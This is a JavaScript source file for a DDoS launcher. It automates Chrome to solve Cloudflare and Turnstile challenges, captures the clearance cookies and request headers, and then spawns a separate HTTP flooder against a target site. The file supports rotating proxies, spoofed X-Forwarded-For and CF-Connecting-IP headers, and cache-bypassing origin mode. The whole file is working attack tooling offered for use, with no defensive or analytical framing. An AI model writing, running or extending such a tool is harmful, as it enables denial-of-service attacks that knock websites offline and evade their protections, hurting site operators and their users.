// language: JavaScript, file: browser.js
// Puppeteer CF bypass + Go HTTP/3 (QUIC) flooder launcher
//
// Usage:
//   node browser.js <target> <time> <rate> [options]
//
// Options:
//   --headless    true | false | new | legacy | shell
//   --headers     basic | undetect
//   --proxy       proxy.txt
//   --workers     number of concurrent browsers (default: 1)
//   --go-threads  goroutines inside each Go flooder (default: 4)
//   --conns       QUIC conns per thread (default: 4)
//   --host        Override Host: header (origin bypass)
//   --post        POST body (default: auto)
//   --idle        QUIC idle timeout seconds (default: 60)
//   --origin      Enable origin mode (bypass CF cache)
//   --no-spoof-ip Disable X-Forwarded-For / CF-Connecting-IP spoofing
//   --no-pmtu     Disable QUIC path MTU discovery
//   --strict-tls  Verify TLS certificates (default: skip)
//   --fp          Override fingerprint profile (chrome120, android12, ...)

const puppeteer = require('rebrowser-puppeteer-core');
const fs = require("fs");
const path = require("path");
const net = require("net");
const { spawn, execFileSync } = require('child_process');
const os = require('os');
const { solveTurnstile, installHook } = require('./mouser');

// ============ ENV ============
const CHROME_PATH = process.env.CHROME_PATH;
if (!CHROME_PATH) {
  throw new Error("CHROME_PATH environment variable must be set to a Chrome executable");
}

const FLOOD_BIN = process.env.FLOOD_BIN || "./flood";
const FLOODER_JS = process.env.FLOODER_JS || path.join(__dirname, "bypasscf.js");

// ============ CLEANUP ============
const runningGo = new Set();

function cleanup() {
  for (const p of runningGo) {
    try { p.kill('SIGTERM'); } catch (e) {}
  }
  runningGo.clear();
}

process.on('SIGINT', () => { cleanup(); process.exit(0); });
process.on('SIGTERM', () => { cleanup(); process.exit(0); });
process.on('exit', cleanup);
process.on('uncaughtException', (e) => {
  console.error('\x1b[31m[uncaughtException]\x1b[0m', e);
  cleanup();
  process.exit(1);
});
process.on('unhandledRejection', (e) => {
  console.error('\x1b[31m[unhandledRejection]\x1b[0m', e);
  cleanup();
  process.exit(1);
});

// ============ ARG PARSING ============
if (process.argv.length < 5) {
  console.log(
    `\n\x1b[90mUsage:\x1b[0m\n\n` +
    `  \x1b[36mnode browser.js\x1b[0m <target> <time> <rate> [options]\n\n` +
    `\x1b[90mOptions:\x1b[0m\n` +
    `  \x1b[36m--headless\x1b[0m    true | false | new | legacy | shell\n` +
    `  \x1b[36m--headers\x1b[0m     basic | undetect\n` +
    `  \x1b[36m--proxy\x1b[0m       proxy.txt\n` +
    `  \x1b[36m--workers\x1b[0m     number of concurrent browsers (default: 1)\n` +
    `  \x1b[36m--go-threads\x1b[0m  goroutines inside each Go flooder (default: 4)\n` +
    `  \x1b[36m--conns\x1b[0m       QUIC conns per thread (default: 4)\n` +
    `  \x1b[36m--host\x1b[0m        Override Host: header (origin bypass)\n` +
    `  \x1b[36m--post\x1b[0m        POST body (default: auto)\n` +
    `  \x1b[36m--idle\x1b[0m        QUIC idle timeout seconds (default: 60)\n` +
    `  \x1b[36m--origin\x1b[0m      Enable origin mode (bypass CF cache)\n` +
    `  \x1b[36m--no-spoof-ip\x1b[0m Disable IP header spoofing\n` +
    `  \x1b[36m--no-pmtu\x1b[0m     Disable QUIC path MTU discovery\n` +
    `  \x1b[36m--strict-tls\x1b[0m  Verify TLS certificates (default: skip)\n` +
    `  \x1b[36m--fp\x1b[0m          Override fingerprint profile\n`
  );
  process.exit(1);
}

const host = process.argv[2];
const durationRaw = process.argv[3];
const rateRaw = process.argv[4];
const args = process.argv.slice(5);

const getArgValue = (name) => {
  const idx = args.indexOf(name);
  return idx !== -1 && args[idx + 1] && !args[idx + 1].startsWith('--') ? args[idx + 1] : null;
};
const getArgFlag = (name) => args.includes(name);

// Validate duration/rate early
const duration = parseInt(durationRaw, 10);
const rate = parseInt(rateRaw, 10);
if (!Number.isFinite(duration) || duration <= 0) {
  console.error(`\x1b[31m[ERROR]\x1b[0m Invalid duration: ${durationRaw}`);
  process.exit(1);
}
if (!Number.isFinite(rate) || rate <= 0) {
  console.error(`\x1b[31m[ERROR]\x1b[0m Invalid rate: ${rateRaw}`);
  process.exit(1);
}

const headlessArg = getArgValue('--headless');
const headersArg = getArgValue('--headers');
const proxyFile = getArgValue('--proxy');
const noProxy = getArgFlag('--no-proxy');
const workersCount = Math.max(1, parseInt(getArgValue('--workers'), 10) || 1);
const goThreads = Math.max(1, parseInt(getArgValue('--go-threads'), 10) || 4);
const connsPerThread = Math.max(1, parseInt(getArgValue('--conns'), 10) || 4);
const hostOverride = getArgValue('--host') || '';
const postData = getArgValue('--post') || '';
const idleSec = Math.max(1, parseInt(getArgValue('--idle'), 10) || 60);
const fpOverride = getArgValue('--fp') || '';
const browserArg = getArgValue('--browser') || '';

const originMode = getArgFlag('--origin');
const noSpoofIP = getArgFlag('--no-spoof-ip');
const noPMTU = getArgFlag('--no-pmtu');
const strictTLS = getArgFlag('--strict-tls');

const headers_types = ['basic', 'undetect'];
const headlessModes = ['legacy', 'new', 'shell', 'true', 'false'];

if (headersArg && !headers_types.includes(headersArg)) {
  console.error(`\x1b[31m[ERROR]\x1b[0m Invalid headers type: ${headersArg}`);
  process.exit(1);
}
if (headlessArg && !headlessModes.includes(headlessArg)) {
  console.error(`\x1b[31m[ERROR]\x1b[0m Invalid headless mode: ${headlessArg}`);
  process.exit(1);
}
const headless = headlessArg || 'new';

// ============ USER AGENTS ============
const userAgents = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
];

// Derive Go fingerprint profile from UA
function fpFromUA(ua) {
  if (/Android/i.test(ua)) return 'android12';
  if (/Macintosh/i.test(ua)) return 'macos';
  if (/Linux/i.test(ua)) return 'linux';
  const m = ua.match(/Chrome\/(\d+)/);
  if (m) {
    const ver = parseInt(m[1], 10);
    // Map to closest known profile
    if (ver >= 124) return 'chrome124';
    if (ver === 123) return 'chrome123';
    if (ver === 122) return 'chrome122';
    if (ver === 121) return 'chrome121';
    if (ver === 120) return 'chrome120';
    return 'chrome122';
  }
  return 'chrome122';
}

// ============ PROXY HELPERS ============
function readProxiesFromFile(filePath) {
  try {
    return fs.readFileSync(filePath, 'utf8')
      .trim()
      .split(/\r?\n/)
      .filter(l => l.trim() && !l.startsWith('#'))
      .map(l => l.trim());
  } catch (e) {
    console.error(`\x1b[31m[ERROR]\x1b[0m Error reading proxy file: ${e.message}`);
    return [];
  }
}

async function checkProxy(proxy) {
  return new Promise((resolve) => {
    const clean = proxy.replace(/^(socks5h?|socks4|https?):\/\//, '');
    const at = clean.lastIndexOf('@');
    const hostPort = at !== -1 ? clean.slice(at + 1) : clean;
    const parts = hostPort.split(':');
    const ip = parts[0];
    const port = parseInt(parts[1], 10);
    if (!ip || !Number.isFinite(port)) return resolve(false);

    let done = false;
    const finish = (ok) => {
      if (done) return;
      done = true;
      try { socket.destroy(); } catch (e) {}
      resolve(ok);
    };

    const socket = net.createConnection({ host: ip, port }, () => finish(true));
    socket.setTimeout(3000, () => finish(false));
    socket.on('error', () => finish(false));
  });
}

const sleep = (s) => new Promise(r => setTimeout(r, s * 1000));

// ============ HEADER FILTER / PROFILE ============
const SKIP_HEADERS = new Set([
  'connection', 'keep-alive', 'proxy-authenticate', 'proxy-authorization',
  'te', 'trailer', 'transfer-encoding', 'upgrade',
  'content-length', 'host',
  ':method', ':path', ':scheme', ':authority',
]);

function filterHeaders(hdrs) {
  const out = {};
  for (const [k, v] of Object.entries(hdrs || {})) {
    if (k.startsWith(':')) continue;
    if (SKIP_HEADERS.has(k.toLowerCase())) continue;
    if (v === '' || v === undefined || v === null) continue; // skip empty values
    out[k] = v;
  }
  return out;
}

// "undetect" adds typical Chrome navigation headers if not already present
function applyHeaderProfile(hdrs, mode) {
  const out = { ...(hdrs || {}) };
  if (mode === 'undetect') {
    const defaults = {
      'sec-ch-ua-mobile': '?0',
      'sec-ch-ua-platform': (hdrs && hdrs['sec-ch-ua-platform']) || '"Windows"',
      'upgrade-insecure-requests': '1',
      'sec-fetch-site': 'none',
      'sec-fetch-mode': 'navigate',
      'sec-fetch-user': '?1',
      'sec-fetch-dest': 'document',
      'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
      'accept-language': 'en-US,en;q=0.9',
    };
    for (const [k, v] of Object.entries(defaults)) {
      // Case-insensitive check if header already exists
      const exists = Object.keys(out).some(existing => existing.toLowerCase() === k.toLowerCase());
      if (!exists) out[k] = v;
    }
  }
  return out;
}

// ============ SPAWN NODE FLOODER (bypasscf.js) ============
function runGoFlooder(opts) {
  const ua = opts.userAgent || userAgents[0];
  const threads = Math.max(1, parseInt(opts.threads, 10) || 1);
  const rate = Math.max(1, parseInt(opts.rate, 10) || 1);

  const hdrs = filterHeaders(applyHeaderProfile(opts.headers, headersArg || 'basic'));
  const cookieStr = opts.cookies || '';
  if (cookieStr) hdrs['cookie'] = cookieStr;
  if (ua) hdrs['user-agent'] = ua;
  if (hostOverride) hdrs[':authority'] = hostOverride;

  const cliArgs = [
    FLOODER_JS,
    opts.target,
    String(opts.duration),
    String(rate),
    String(threads),
    opts.proxy || '-',
    '--ua', ua,
    '--browser', browserArg || 'chrome',
    '--headers', JSON.stringify(hdrs),
  ];
  if (opts.cookies) cliArgs.push('--getcookie', cookieStr);

  console.log(
    `\x1b[90m[INFO]\x1b[0m \x1b[36mSpawn Node flooder:\x1b[0m node ${FLOODER_JS} ` +
    `${opts.target} ${opts.duration}s rate=${rate} threads=${threads} proxy=${opts.proxy || 'direct'}`
  );

  const proc = spawn(process.execPath, cliArgs, {
    stdio: ['ignore', 'pipe', 'pipe'],
    env: {
      ...process.env,
      FLOODER_NO_GETCOOKIE: 'true',
      BYPASSR2_MAX_CONNS: String(rate * (browserArg ? 4 : 4) + 16),
      ...(noSpoofIP ? { FLOODER_SPOOF_IP: 'false' } : {}),
    },
  });
  runningGo.add(proc);

  proc.stdout.on('data', (d) => process.stdout.write(d));
  proc.stderr.on('data', (d) => process.stderr.write(`\x1b[90m[node]\x1b[0m ${d}`));

  proc.on('error', (e) => {
    console.log(`\x1b[31m[node-flooder error]\x1b[0m ${e.message}`);
    runningGo.delete(proc);
  });
  proc.on('exit', (code, sig) => {
    runningGo.delete(proc);
    console.log(`\x1b[90m[INFO]\x1b[0m Node flooder exited: code=${code} sig=${sig || 'none'}`);
  });

  return proc;
}

// ============ PUPPETEER CF BYPASS ============
const CF_TITLES = [
  'Just a moment...',
  'Checking your browser...',
  'Checking your browser before accessing',
  'Attention Required! | Cloudflare',
  'One moment, please...',
  'Please Wait... | Cloudflare',
  'DDoS-Guard',
];

function isCFChallenge(title) {
  if (!title) return false;
  return CF_TITLES.some(t => title.includes(t));
}


function pickFreePort() {
  return new Promise((resolve) => {
    const srv = net.createServer();
    srv.listen(0, '127.0.0.1', () => {
      const p = srv.address().port;
      srv.close(() => resolve(p));
    });
    srv.on('error', () => resolve(0));
  });
}

async function launchChrome(proxy = null) {
  const userDataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'cf-bypass-'));
  const port = (await pickFreePort()) || 9222;
  const chromeArgs = [
    '--no-sandbox',
    '--disable-dev-shm-usage',
    '--ignore-certificate-errors',
    '--disable-gpu',
    '--no-first-run',
    '--disable-blink-features=AutomationControlled',
    '--window-position=0,0',
    '--window-size=1069,616',
    '--force-device-scale-factor=1',
    `--user-data-dir=${userDataDir}`,
    `--remote-debugging-port=${port}`,
  ];
  if (proxy) chromeArgs.push(`--proxy-server=${proxy}`);
  chromeArgs.push('about:blank');

  const proc = spawn(CHROME_PATH, chromeArgs, { stdio: ['ignore', 'ignore', 'ignore'], detached: true });
  proc.unref();
  return { proc, port, userDataDir };
}

async function connectChrome(port, timeoutMs = 15000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    try {
      const r = await fetch(`http://127.0.0.1:${port}/json/version`);
      if (r.ok) {
        await new Promise(r => setTimeout(r, 200));
        return await puppeteer.connect({
          browserURL: `http://127.0.0.1:${port}`,
        });
      }
    } catch (e) {}
    await new Promise(r => setTimeout(r, 150));
  }
  throw new Error('Chrome DevTools endpoint not ready on port ' + port);
}

async function waitBypass(page, maxSeconds = 90, url = host, opts = {}) {
  const t0 = Date.now();
  const deadline = t0 + maxSeconds * 1000;
  const origin = new URL(url).origin;
  let lastClick = 0;
  let lastLog = 0;
  console.log(`\x1b[90m[INFO]\x1b[0m \x1b[36mwaitBypass:\x1b[0m max=${maxSeconds}s`);
  while (Date.now() < deadline) {
    const title = await page.evaluate(() => document.title).catch(() => '');
    if (title && !isCFChallenge(title)) return title;
    const ev = await page.evaluate(() => (window.__cfEv || []).map((x) => x[1])).catch(() => []);
    const armed = ev.includes('interactiveBegin') && !ev.includes('interactiveEnd') && !ev.includes('complete');
    if (armed && Date.now() - lastClick > 4000) {
      if (lastClick === 0) lastClick = t0 + 1500; // first click waits ~8s like tracker
      lastClick = Date.now();
      console.log(`\x1b[90m[INFO]\x1b[0m \x1b[36mclicking\x1b[0m at ${Math.round((Date.now() - t0) / 1000)}s`);
      const r = await solveTurnstile(page, { hooked: true, url: origin, waitWidgetMs: 8000, pressWaitMs: opts && opts.pressWaitMs != null ? opts.pressWaitMs : 8000, maxClicks: 1, clickTimeoutMs: 25000 }).catch((e) => ({ err: String(e && e.message || e) }));
      console.log(`\x1b[90m[INFO]\x1b[0m \x1b[36mTurnstile:\x1b[0m ${r ? `clicks=${r.clicks} ok=${r.ok ? 1 : 0} survived=${r.survived ? 1 : 0} ck=${r.clearance ? 'yes' : 'no'} nav=${r.navigated ? 'yes' : 'no'} ev=${(r.events || []).join(',')}` : 'no result'}${r && r.err ? ' err=' + r.err : ''}`);
      if (r && !r.ok && Date.now() + 6000 < deadline) {
        console.log(`\x1b[90m[INFO]\x1b[0m \x1b[36mreload\x1b[0m (widget rejected, fresh challenge)`);
        await page.reload({ waitUntil: 'domcontentloaded', timeout: 60000 }).catch(() => {});
        lastClick = Date.now();
      }
    }
    if (Date.now() - lastLog >= 5000) {
      lastLog = Date.now();
      console.log(`\x1b[90m[INFO]\x1b[0m \x1b[36mwaiting (${Math.round((Date.now() - t0) / 1000)}s)...\x1b[0m ev=${ev.join(',')}`);
    }
    await sleep(0.25);
  }
  return null;
}

async function Browser(proxy = null, retryCount = 0) {
  const MAX_RETRY = 2;
  let userAgent = userAgents[Math.floor(Math.random() * userAgents.length)];

  let browserInstance = null;
  let proc = null;
  let userDataDir = null;

  try {
    const launched = await launchChrome(proxy);
    proc = launched.proc;
    userDataDir = launched.userDataDir;
    browserInstance = await connectChrome(launched.port);

    const page = await browserInstance.newPage();
    await page.setViewport({ width: 1053, height: 608, deviceScaleFactor: 1 });

    // Use the real headless Chrome UA (consistent with sec-ch-ua headers)
    if (!headlessArg || headless === 'false') {
      const realUA = await page.evaluate(() => navigator.userAgent).catch(() => '');
      if (realUA) userAgent = realUA;
    }

    let capturedHeaders = {};
    let capturedPostData = '';
    const targetHost = host.split('://')[1]?.split('/')[0] || host;

    page.on('request', (req) => {
      try {
        const url = req.url();
        if (url.includes(targetHost)) {
          capturedHeaders = req.headers();
          const pd = req.postData();
          if (pd) capturedPostData = pd;
        }
      } catch (e) {}
    });

    console.log(`\x1b[90m[INFO]\x1b[0m \x1b[32mOpening\x1b[0m ${host} \x1b[90m(proxy=${proxy || 'none'})\x1b[0m`);

    await installHook(page);
    const nav = await page.goto(host, { waitUntil: 'domcontentloaded', timeout: 60000 });
    const status = nav ? nav.status() : 0;
    console.log(`\x1b[90m[INFO]\x1b[0m \x1b[36mHTTP Status:\x1b[0m \x1b[32m${status}\x1b[0m`);

    await sleep(1);

    const title = await page.evaluate(() => document.title).catch(() => '');
    console.log(`\x1b[90m[INFO]\x1b[0m \x1b[36mTitle:\x1b[0m \x1b[32m${title}\x1b[0m`);

    if (isCFChallenge(title)) {
      console.log(`\x1b[90m[INFO]\x1b[0m \x1b[36mCF Challenge — waiting for bypass...\x1b[0m`);
      const t = await waitBypass(page, 90);
      if (!t) {
        console.log(`\x1b[31m[ERROR]\x1b[0m CF not bypassed after 90s`);
        await browserInstance.close().catch(() => {});
        try { process.kill(-proc.pid, 'SIGKILL'); } catch (e) {}
        return null;
      }
      console.log(`\x1b[90m[INFO]\x1b[0m \x1b[32mCF bypassed!\x1b[0m`);
    }

    const finalUA = await page.evaluate(() => navigator.userAgent).catch(() => userAgent);
    const uaPlatform = /Macintosh/i.test(finalUA) ? '"macOS"' : (/Android/i.test(finalUA) ? '"Android"' : (/Linux/i.test(finalUA) ? '"Linux"' : '"Windows"'));
    capturedHeaders = { ...capturedHeaders, 'sec-ch-ua-platform': uaPlatform, 'sec-ch-ua-mobile': /Android/i.test(finalUA) ? '?1' : '?0' };
    const PageTitle = await page.title().catch(() => 'Failed');
    console.log(`\x1b[90m[INFO]\x1b[0m \x1b[36mPage Title:\x1b[0m \x1b[32m${PageTitle}\x1b[0m`);

    const originUrl = new URL(host).origin;
    const cookies = await page.cookies(originUrl).catch(() => []);
    const cookieString = cookies.map(c => `${c.name}=${c.value}`).join('; ');
    if (cookieString) {
      console.log(`\x1b[90m[INFO]\x1b[0m \x1b[36mCookies:\x1b[0m \x1b[32m${cookieString.slice(0, 80)}…\x1b[0m`);
    }

    await browserInstance.close().catch(() => {});
    try { process.kill(-proc.pid, 'SIGKILL'); } catch (e) {}
    try { fs.rmSync(userDataDir, { recursive: true, force: true }); } catch (e) {}

    return {
      title: PageTitle,
      headersall: capturedHeaders,
      cookies: cookieString,
      userAgent: finalUA,
      proxy,
      isBlocked: false,
      capturedPostData,
    };
  } catch (e) {
    console.error(`\x1b[31m[ERROR]\x1b[0m ${e.message}`);
    if (browserInstance) await browserInstance.close().catch(() => {});
    if (proc) { try { process.kill(-proc.pid, 'SIGKILL'); } catch (err) {} }
    if (userDataDir) { try { fs.rmSync(userDataDir, { recursive: true, force: true }); } catch (err) {} }

    if (retryCount < MAX_RETRY) {
      console.log(`\x1b[90m[INFO]\x1b[0m retry ${retryCount + 1}/${MAX_RETRY}...`);
      await sleep(2);
      return Browser(proxy, retryCount + 1);
    }
    return null;
  }
}

// ============ START ONE BROWSER + FLOODER ============
async function Start(hostArg, proxy = null, retryCount = 0) {
  const MAX_RETRY = 3;
  try {
    const response = await Browser(proxy);
    if (!response || response.isBlocked) return null;

    if (isCFChallenge(response.title)) {
      if (retryCount < MAX_RETRY) return Start(hostArg, proxy, retryCount + 1);
      return null;
    }

    if (!response.cookies || response.cookies.length === 0) {
      console.log(`\x1b[33m[WARN]\x1b[0m No cookies from ${proxy || 'direct'}`);
      return null;
    }

    console.log(`\x1b[32m[OK]\x1b[0m Bypass OK — launching H3 QUIC flooder`);
    console.log(
      `\x1b[90m[INFO]\x1b[0m Mode: \x1b[36mHTTP/3 (QUIC)\x1b[0m | ` +
      `Threads: \x1b[36m${goThreads}\x1b[0m | Conns/thr: \x1b[36m${connsPerThread}\x1b[0m | ` +
      `FP: \x1b[36m${fpOverride || fpFromUA(response.userAgent)}\x1b[0m`
    );

    runGoFlooder({
      target: hostArg,
      duration,
      rate,
      threads: goThreads,
      conns: connsPerThread,
      idle: idleSec,
      userAgent: response.userAgent,
      cookies: response.cookies,
      headers: response.headersall,
      postData: postData || response.capturedPostData || '',
      hostOverride,
      proxy: proxy || '',
      fp: fpOverride || fpFromUA(response.userAgent),
    });

    return response;
  } catch (e) {
    console.log(`\x1b[31m[ERROR]\x1b[0m ${e.message}`);
    if (retryCount < MAX_RETRY) {
      await sleep(1);
      return Start(hostArg, proxy, retryCount + 1);
    }
    return null;
  }
}

// ============ RUN WITH PROXY LIST ============
async function RunWithProxy(file) {
  const proxies = readProxiesFromFile(file);
  if (proxies.length === 0) {
    console.log(`\x1b[31m[ERROR]\x1b[0m No proxies in ${file}`);
    process.exit(1);
  }

  console.log(`\x1b[90m[INFO]\x1b[0m Loaded \x1b[32m${proxies.length}\x1b[0m proxies`);
  console.log(`\x1b[90m[INFO]\x1b[0m Searching for \x1b[32m${workersCount}\x1b[0m active proxies...`);

  // Shuffle proxies so we don't always try the first ones
  const shuffled = [...proxies].sort(() => Math.random() - 0.5);
  const used = new Set();
  const successful = [];

  // Sequential probing but stop as soon as we have enough workers
  // (parallel works too, but sequential keeps logs readable & avoids
  //  spawning too many Chromes at once on weak machines)
  for (const proxy of shuffled) {
    if (successful.length >= workersCount) break;
    if (used.has(proxy)) continue;
    used.add(proxy);

    const alive = await checkProxy(proxy);
    if (!alive) {
      console.log(`\x1b[31m[✗]\x1b[0m ${proxy} dead`);
      continue;
    }

    console.log(`\x1b[32m[✓]\x1b[0m ${proxy} alive, testing bypass...`);
    const res = await Start(host, proxy);
    if (res && res.cookies) {
      successful.push({ proxy, result: res });
      console.log(`\x1b[32m[✓]\x1b[0m session OK (${successful.length}/${workersCount})`);
    } else {
      console.log(`\x1b[31m[✗]\x1b[0m ${proxy} bypass failed`);
    }
  }

  if (successful.length === 0) {
    console.log(`\x1b[31m[ERROR]\x1b[0m No working proxies`);
    process.exit(1);
  }

  console.log(`\x1b[32m[INFO]\x1b[0m ${successful.length} H3 flooder(s) spawned`);
  console.log(`\x1b[90m[INFO]\x1b[0m Auto-exit in ${duration + 10}s...`);

  setTimeout(() => {
    console.log(`\x1b[90m[INFO]\x1b[0m All flooders completed. Killing Go processes.`);
    cleanup();
    process.exit(0);
  }, (duration + 10) * 1000);
}

// ============ MAIN ============
if (proxyFile && !noProxy) {
  RunWithProxy(proxyFile);
} else {
  console.log(`\x1b[90m[INFO]\x1b[0m No proxy — running single H3 flooder with direct connection`);
  Start(host).then((result) => {
    if (!result) {
      console.log(`\x1b[31m[ERROR]\x1b[0m Failed`);
      process.exit(1);
    }
    setTimeout(() => {
      cleanup();
      process.exit(0);
    }, (duration + 10) * 1000);
  });
}
